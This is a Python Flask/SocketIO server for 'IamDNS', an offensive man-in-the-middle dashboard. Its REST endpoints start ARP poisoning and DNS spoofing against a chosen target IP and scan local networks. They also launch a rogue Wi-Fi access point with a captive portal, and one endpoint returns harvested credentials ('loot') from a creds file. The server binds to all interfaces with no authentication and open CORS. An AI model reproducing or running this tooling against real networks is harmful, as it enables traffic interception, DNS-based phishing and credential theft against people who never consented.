#!/usr/bin/env python3
import eventlet
eventlet.monkey_patch()

"""
IamDNS Web Server — Flask + SocketIO Dashboard Backend
=======================================================
Runs the IamDNS engine in-process and exposes:
  • REST API  for configuration, control, and status
  • SocketIO  for real-time push (packet log, stats, scan results)

Start with:
    ./start_dashboard.sh
"""

import warnings
# Suppress eventlet deprecation warnings for a cleaner tactical output
warnings.filterwarnings("ignore", category=DeprecationWarning, module="eventlet")

import subprocess
import argparse
import ipaddress
import json
import logging
import os
import platform
import queue
import re
import socket
import sys
import threading
import time
from collections import deque
from datetime import datetime
from functools import wraps
from pathlib import Path
from typing import Any, Dict, List, Optional

# ── Flask & SocketIO ──────────────────────────────────────────────────────────
from flask import Flask, jsonify, render_template, request, abort
from flask_socketio import SocketIO, emit

# ── IamDNS engine ────────────────────────────────────────────────────────────
# Patch sys.path so server.py finds iamDNS even when run from a different cwd
sys.path.insert(0, str(Path(__file__).parent))

try:
    import iamDNS as engine_module
    from iamDNS import (
        ARPPoisoner, DNSSpoofer, Stats,
        validate_ip, validate_interface, validate_domain, parse_dns_rules,
        load_rules_file, scan_network, detect_gateway, get_local_ip,
        get_mac, check_ip_forwarding, disable_ip_forwarding,
    )
    from scapy.all import get_if_list
    import database
    import recon
    import striker
    SCAPY_AVAILABLE = True
except ImportError as _e:
    SCAPY_AVAILABLE = False
    print(f"[WARN] Scapy/iamDNS import failed ({_e}). Running in DEMO mode.")

# =============================================================================
# App setup
# =============================================================================

BASE_DIR = Path(__file__).parent
app = Flask(__name__, template_folder="templates", static_folder="static")
app.config["SECRET_KEY"] = os.urandom(24).hex()
socketio = SocketIO(app, cors_allowed_origins="*", async_mode="eventlet")

logging.basicConfig(level=logging.INFO)
log = logging.getLogger("iamDNS.server")

def url_with_cache(url):
    """Adds a cache-busting timestamp to a URL."""
    return f"{url}?v={int(time.time())}"

@app.context_processor
def inject_helpers():
    return dict(url_with_cache=url_with_cache)

# =============================================================================
# Global engine state
# =============================================================================

class EngineState:
    """Shared mutable state for the running engine."""

    def __init__(self):
        self.lock = threading.Lock()
        self.running = False
        self.poisoner: Optional[ARPPoisoner] = None
        self.spoofer: Optional[DNSSpoofer] = None
        self.stats: Optional[Stats] = None
        self.config: Dict = {}

        # Ring buffer of the last 500 log entries
        self.log_buffer: deque = deque(maxlen=500)

        # Ring buffer of the last 200 spoofed DNS events
        self.dns_events: deque = deque(maxlen=200)

        # Latest scan results
        self.scan_results: List[Dict] = []

        # DNS rules currently in effect
        self.dns_rules: Dict[str, str] = {}

        # Historical stats for sparklines (last 60 data points, ~1 per second)
        self.stats_history: deque = deque(maxlen=60)

    def push_log(self, level: str, msg: str):
        entry = {
            "ts": datetime.now().strftime("%H:%M:%S"),
            "level": level,
            "msg": msg,
        }
        self.log_buffer.append(entry)
        socketio.emit("log_entry", entry)

    def push_dns_event(self, event: Dict):
        self.dns_events.append(event)
        socketio.emit("dns_event", event)

    def push_stats(self):
        if not self.stats:
            return
        snap = self.stats.snapshot()
        self.stats_history.append(
            {"ts": time.time(), "spoofed": snap["dns_spoofed"], "arp": snap["arp_sent"]}
        )
        socketio.emit("stats_update", snap)

_state = EngineState()
_db = database.Database()
_recon = recon.DeepScanner(_db) if SCAPY_AVAILABLE else None
_striker = striker.StrikerEngine() if SCAPY_AVAILABLE else None

# =============================================================================
# Demo mode — synthetic data when Scapy unavailable
# =============================================================================

_demo_thread: Optional[threading.Thread] = None
_demo_stop = threading.Event()

DEMO_DOMAINS = [
    "example.com", "login.corp.local", "update.windows.fake",
    "bank.phishtest.com", "api.evil.org",
]
DEMO_SOURCES = ["192.168.1.50", "192.168.1.51", "192.168.1.52"]

def _demo_loop():
    import random
    tick = 0
    while not _demo_stop.is_set():
        tick += 1
        # Simulate DNS event
        domain = random.choice(DEMO_DOMAINS)
        is_spoof = random.random() > 0.3
        event = {
            "ts": datetime.now().strftime("%H:%M:%S"),
            "domain": domain,
            "src": random.choice(DEMO_SOURCES),
            "type": "SPOOF" if is_spoof else "FORWARD",
            "dest": f"10.0.0.{random.randint(1,20)}" if is_spoof else "upstream",
        }
        _state.push_dns_event(event)
        if is_spoof:
            _state.push_log("WARN", f"[SPOOF] {domain} → {event['dest']}")
        else:
            _state.push_log("INFO", f"[FWD]   {domain} (passthrough)")

        # Bump fake counters
        if _state.stats:
            _state.stats.bump("arp_sent")
            _state.stats.bump("arp_sent")
            _state.stats.bump("dns_intercepted")
            if is_spoof:
                _state.stats.bump("dns_spoofed", domain)
            else:
                _state.stats.bump("dns_forwarded")

        _state.push_stats()
        _demo_stop.wait(1.2)

# =============================================================================
# Engine control helpers
# =============================================================================

class PatchedDNSSpoofer(DNSSpoofer if SCAPY_AVAILABLE else object):
    """Wraps DNSSpoofer to bridge packet events into SocketIO."""

    def _send_spoof_response(self, pkt, queried_name, spoofed_ip):
        super()._send_spoof_response(pkt, queried_name, spoofed_ip)
        event = {
            "ts": datetime.now().strftime("%H:%M:%S"),
            "domain": queried_name.rstrip("."),
            "src": pkt["IP"].src if pkt.haslayer("IP") else "?",
            "type": "SPOOF",
            "dest": spoofed_ip,
        }
        _state.push_dns_event(event)
        _state.push_log("WARN", f"[SPOOF] {event['domain']} → {spoofed_ip} (src={event['src']})")

    def _handle_packet(self, pkt):
        super()._handle_packet(pkt)
        # Forward-only packets already counted in parent


def _start_engine(config: Dict) -> Dict:
    """
    Validate config and start the ARP poisoner + DNS spoofer.
    Returns {'ok': True} or {'ok': False, 'error': str}.
    """
    if _state.running:
        return {"ok": False, "error": "Engine already running"}

    if not SCAPY_AVAILABLE:
        # Demo mode
        global _demo_stop, _demo_thread
        _demo_stop.clear()
        _state.stats = Stats()
        _state.config = config
        _state.dns_rules = config.get("dns_rules", {})
        _state.running = True
        _demo_thread = threading.Thread(target=_demo_loop, daemon=True)
        _demo_thread.start()
        _state.push_log("INFO", "[DEMO] Engine started in demo mode (Scapy not available)")
        return {"ok": True, "demo": True}

    try:
        iface = validate_interface(config["iface"])
        target = validate_ip(config["target"])
        gateway = validate_ip(config.get("gateway") or detect_gateway(iface) or "")

        if target == gateway:
            return {"ok": False, "error": f"Target IP ({target}) cannot be same as Gateway IP. MITM requires two distinct nodes."}

        dns_rules = config.get("dns_rules", {})

        check_ip_forwarding(iface)

        stats = Stats()
        _state.stats = stats

        poisoner = ARPPoisoner(
            iface=iface, target_ip=target,
            gateway_ip=gateway,
            interval=float(config.get("arp_interval", 2.0)),
            stats=stats,
        )
        spoofer = (PatchedDNSSpoofer if PatchedDNSSpoofer is not object else DNSSpoofer)(
            iface=iface, target_ip=target,
            dns_rules=dns_rules,
            verbose=config.get("verbose", False),
            pcap_out=config.get("pcap"),
            stats=stats,
        )

        poisoner.start()
        spoofer.start()

        _state.poisoner = poisoner
        _state.spoofer = spoofer
        _state.config = config
        _state.dns_rules = dns_rules
        _state.running = True

        _state.push_log("INFO", f"Engine started | target={target} | gw={gateway} | iface={iface}")
        _state.push_log("INFO", f"DNS rules loaded: {len(dns_rules)}")
        return {"ok": True}

    except Exception as exc:
        log.exception("Engine start failed")
        return {"ok": False, "error": str(exc)}


def _stop_engine():
    """Stop all components and restore the network state."""
    global _demo_thread, _demo_stop

    if not SCAPY_AVAILABLE:
        _demo_stop.set()
        _state.running = False
        _state.push_log("INFO", "[DEMO] Engine stopped")
        return

    try:
        if _state.spoofer:
            _state.spoofer.stop()
        if _state.poisoner:
            _state.poisoner.stop()
            _state.poisoner.restore()
        disable_ip_forwarding()
    except Exception as exc:
        _state.push_log("ERROR", f"Stop error: {exc}")
    finally:
        if _striker:
            _striker.stop()
        _state.running = False
        _state.poisoner = None
        _state.spoofer = None
        _state.push_log("INFO", "Engine stopped — All tactical processes halted")

# =============================================================================
# Background stats pusher
# =============================================================================

def _stats_pusher():
    while True:
        if _state.running and _state.stats:
            _state.push_stats()
        time.sleep(1)

threading.Thread(target=_stats_pusher, daemon=True).start()

# =============================================================================
# REST API
# =============================================================================

def json_response(data: Any, status: int = 200):
    return jsonify(data), status


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/api/status")
def api_status():
    snap = _state.stats.snapshot() if _state.stats else {}
    return json_response({
        "running": _state.running,
        "scapy_available": SCAPY_AVAILABLE,
        "config": _state.config,
        "dns_rules": _state.dns_rules,
        "stats": snap,
        "scan_results": _state.scan_results,
        "db_hosts": _db.get_all_hosts(),
    })


@app.route("/api/interfaces")
def api_interfaces():
    if not SCAPY_AVAILABLE:
        return json_response({"interfaces": ["eth0", "wlan0", "lo"]})
    ifaces = get_if_list()
    details = []
    for iface in ifaces:
        ip = get_local_ip(iface) or "N/A"
        details.append({"name": iface, "ip": ip})
    return json_response({"interfaces": details})


@app.route("/api/gateway")
def api_gateway():
    iface = request.args.get("iface", "eth0")
    if not SCAPY_AVAILABLE:
        return json_response({"gateway": "192.168.1.1"})
    gw = detect_gateway(iface) or ""
    return json_response({"gateway": gw})


@app.route("/api/scan", methods=["POST"])
def api_scan():
    data = request.get_json(force=True, silent=True) or {}
    iface = data.get("iface", "eth0")
    cidr = data.get("cidr")

    if not SCAPY_AVAILABLE:
        return _generate_demo_scan()

    try:
        iface = validate_interface(iface)
        if not cidr:
            local = get_local_ip(iface)
            if not local:
                return json_response({"error": "Cannot determine local IP"}, 400)
            import ipaddress as _ipa
            cidr = str(_ipa.IPv4Network(local + "/24", strict=False))

        # Use new DeepScanner if available
        if SCAPY_AVAILABLE and _recon:
            _recon.active_scan(iface, cidr, mode=data.get("mode", "balanced"))
            hosts = _db.get_all_hosts()
        else:
            hosts = scan_network(iface, cidr, timeout=3)
        
        _state.scan_results = hosts
        socketio.emit("scan_results", hosts)
        return json_response({"hosts": hosts})
    except PermissionError:
        _state.push_log("WARN", f"Scanner: Permission Denied on {iface}. Falling back to Demo Mode.")
        return _generate_demo_scan()
    except Exception as exc:
        # Check if error message contains permission denied keywords (common in Scapy/Linux)
        err_str = str(exc).lower()
        if "not permitted" in err_str or "permission denied" in err_str:
            _state.push_log("WARN", f"Scanner: Access Denied ({exc}). Falling back to Demo Mode.")
            return _generate_demo_scan()
        return json_response({"error": str(exc)}, 400)


def _generate_demo_scan():
    """Generates a high-fidelity list of dummy hosts for testing."""
    import random
    # Common OUI prefixes recognized by app.js: vendorHint()
    ouis = ['f4:f5:d8', '08:00:27', 'b8:27:eb', 'a4:c3:f0', 'e4:a7:c5', 'fc:01:7c']
    
    fake = []
    # Always include a probable gateway
    fake.append({"ip": "192.168.0.1", "mac": f"{ouis[5]}:{''.join(random.choices('0123456789abcdef', k=6))}"})
    
    # Add other random hosts
    for i in [10, 25, 42, 112, 150, 203]:
        mac = f"{random.choice(ouis)}:{':'.join(f'{random.randint(0,255):02x}' for _ in range(3))}"
        fake.append({"ip": f"192.168.0.{i}", "mac": mac})
    
    _state.scan_results = fake
    socketio.emit("scan_results", fake)
    return json_response({"hosts": fake})


@app.route("/api/start", methods=["POST"])
def api_start():
    data = request.get_json(force=True, silent=True) or {}

    # Parse inline dns_rules if passed as list of "domain=ip" strings
    raw_rules = data.pop("spoof", []) or []
    if isinstance(raw_rules, str):
        raw_rules = [raw_rules]
    try:
        rules = parse_dns_rules(raw_rules) if SCAPY_AVAILABLE else {}
    except ValueError as exc:
        return json_response({"ok": False, "error": str(exc)}, 400)

    data["dns_rules"] = rules
    result = _start_engine(data)
    status = 200 if result["ok"] else 400
    return json_response(result, status)


@app.route("/api/stop", methods=["POST"])
def api_stop():
    _stop_engine()
    return json_response({"ok": True})


@app.route("/api/rules", methods=["GET"])
def api_rules_get():
    return json_response({"rules": _state.dns_rules})


@app.route("/api/rules", methods=["POST"])
def api_rules_post():
    """
    Add or update DNS rules while engine is running.
    Body: {"rules": ["domain=ip", ...]}  OR  {"domain": "x", "ip": "y"}
    """
    data = request.get_json(force=True, silent=True) or {}
    try:
        if "rules" in data:
            new_rules = parse_dns_rules(data["rules"]) if SCAPY_AVAILABLE else {}
        else:
            domain = validate_domain(data.get("domain", ""))
            ip = validate_ip(data.get("ip", ""))
            new_rules = {domain: ip}
        _state.dns_rules.update(new_rules)
        if _state.spoofer:
            _state.spoofer.dns_rules.update(new_rules)
        _state.push_log("INFO", f"DNS rules updated: +{len(new_rules)} rule(s)")
        socketio.emit("rules_updated", _state.dns_rules)
        return json_response({"ok": True, "rules": _state.dns_rules})
    except Exception as exc:
        return json_response({"ok": False, "error": str(exc)}, 400)


@app.route("/api/rules/<domain>", methods=["DELETE"])
def api_rules_delete(domain: str):
    domain = domain.lower().rstrip(".")
    if domain in _state.dns_rules:
        del _state.dns_rules[domain]
        if _state.spoofer:
            _state.spoofer.dns_rules.pop(domain, None)
        _state.push_log("INFO", f"DNS rule removed: {domain}")
        socketio.emit("rules_updated", _state.dns_rules)
        return json_response({"ok": True})
    return json_response({"ok": False, "error": "Rule not found"}, 404)


@app.route("/api/logs")
def api_logs():
    limit = int(request.args.get("limit", 200))
    entries = list(_state.log_buffer)[-limit:]
    return json_response({"logs": entries})


@app.route("/api/events")
def api_events():
    limit = int(request.args.get("limit", 100))
    events = list(_state.dns_events)[-limit:]
    return json_response({"events": events})


@app.route("/api/history")
def api_history():
    return json_response({"history": list(_state.stats_history)})


@app.route("/api/recon/topology")
def api_recon_topology():
    return json_response(_db.get_topology())


@app.route("/api/recon/hardware")
def api_recon_hardware():
    iface = request.args.get("iface", "wlan0")
    if not SCAPY_AVAILABLE:
        return json_response({"monitor": False, "enhanced": False, "vendor": "Demo"})
    caps = recon.HardwareManager.get_adapter_capabilities(iface)
    return json_response(caps)


# ── Striker AP Endpoints ──────────────────────────────────────────────────

@app.route("/api/striker/start", methods=["POST"])
def api_striker_start():
    if not SCAPY_AVAILABLE or not _striker:
        return json_response({"ok": False, "error": "Striker engine unavailable (Scapy/Root required)"}, 400)
    
    data = request.get_json(force=True, silent=True) or {}
    ssid = data.get("ssid", "IamDNS_Striker")
    channel = int(data.get("channel", 6))
    scenario = data.get("scenario", "wifi")
    rate_limit = data.get("rate_limit") # expect kbit
    isolate = data.get("isolate", True)
    
    # Set scenario for portal server
    os.environ["STRIKER_SCENARIO"] = scenario
    
    # Start the portal server if not already running
    # Check if a process with portal.py is already running
    res = subprocess.run(["pgrep", "-f", "portal.py"], capture_output=True)
    if res.returncode != 0:
        subprocess.Popen([sys.executable, "portal.py"], env=os.environ.copy())
        _state.push_log("DEBUG", "Portal server launched on port 8080")
    
    success = _striker.start(ssid=ssid, channel=channel, rate_limit=rate_limit, isolate=isolate)
    if success:
        _state.push_log("INFO", f"Striker AP started: {ssid} (Ch {channel}) | Rate: {rate_limit or 'Unlimited'} | Isolation: {isolate}")
        return json_response({"ok": True})
    return json_response({"ok": False, "error": "Failed to start AP"}, 400)


@app.route("/api/striker/scan")
def api_striker_scan():
    if not _striker: return json_response({"ssids": []})
    ssids = _striker.get_nearby_ssids()
    return json_response({"ssids": ssids})

@app.route("/api/striker/stop", methods=["POST"])
def api_striker_stop():
    if _striker:
        _striker.stop()
    # Kill portal server
    subprocess.run(["pkill", "-f", "portal.py"], capture_output=True)
    _state.push_log("INFO", "Striker AP stopped - Hardware restored")
    return json_response({"ok": True})

@app.route("/api/striker/status")
def api_striker_status():
    if not _striker: return json_response({"running": False})
    return json_response({
        "running": _striker.running,
        "clients": _striker.get_clients()
    })

@app.route("/api/striker/loot")
def api_striker_loot():
    loot_file = "/tmp/iamdns_loot/creds.txt"
    loot = []
    if os.path.exists(loot_file):
        with open(loot_file, "r") as f:
            loot = f.readlines()
    return json_response({"loot": loot})

# =============================================================================
# SocketIO events
# =============================================================================

@socketio.on("connect")
def on_connect():
    # Send full current state on connect
    snap = _state.stats.snapshot() if _state.stats else {}
    emit("initial_state", {
        "running": _state.running,
        "stats": snap,
        "dns_rules": _state.dns_rules,
        "logs": list(_state.log_buffer)[-100:],
        "events": list(_state.dns_events)[-50:],
        "scan_results": _state.scan_results,
    })

# =============================================================================
# Entry point
# =============================================================================

def build_server_parser():
    p = argparse.ArgumentParser(prog="server", description="IamDNS Web Dashboard")
    p.add_argument("--host", default="0.0.0.0", help="Bind host (default: 0.0.0.0)")
    p.add_argument("--port", type=int, default=5000, help="Bind port (default: 5000)")
    p.add_argument("--debug", action="store_true", help="Flask debug mode")
    return p


if __name__ == "__main__":
    args = build_server_parser().parse_args()
    print(f"\n  IamDNS Dashboard → http://localhost:{args.port}\n")
    socketio.run(app, host=args.host, port=args.port, debug=args.debug, use_reloader=False)
